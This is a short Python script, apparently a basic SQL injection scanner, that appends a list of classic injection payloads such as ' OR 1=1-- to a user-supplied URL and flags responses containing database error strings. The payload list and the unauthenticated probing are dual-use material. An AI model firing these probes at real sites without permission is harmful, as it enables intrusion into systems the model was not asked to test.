import requests
import time

# SQL Injection payloads
payloads = [
    "'",
    "\"",
    "' OR '1'='1",
    "' OR 1=1--",
    "';--",
    "' OR 'a'='a"
]

# SQL error indicators
sql_errors = [
    "sql syntax",
    "mysql_fetch",
    "syntax error",
    "ORA-",
    "SQLSTATE",
    "mysql error"
]


def scan_sql_injection(url):

    print("\nStarting SQL Injection Scan...\n")

    vulnerable = False

    for payload in payloads:

        test_url = url + payload

        try:
            response = requests.get(test_url, timeout=5)

            for error in sql_errors:
                if error.lower() in response.text.lower():

                    print("VULNERABILITY FOUND!")
                    print("Payload:", payload)
                    print("URL:", test_url)

                    with open("report.txt", "a") as file:
                        file.write(f"Vulnerable URL: {test_url}\n")

                    vulnerable = True
                    break

            time.sleep(1)

        except requests.exceptions.RequestException:
            print("Connection Error")

    if not vulnerable:
        print("No SQL Injection vulnerability detected.")


target = input("Enter Target URL (example: http://site.com/page.php?id=1): ")

scan_sql_injection(target)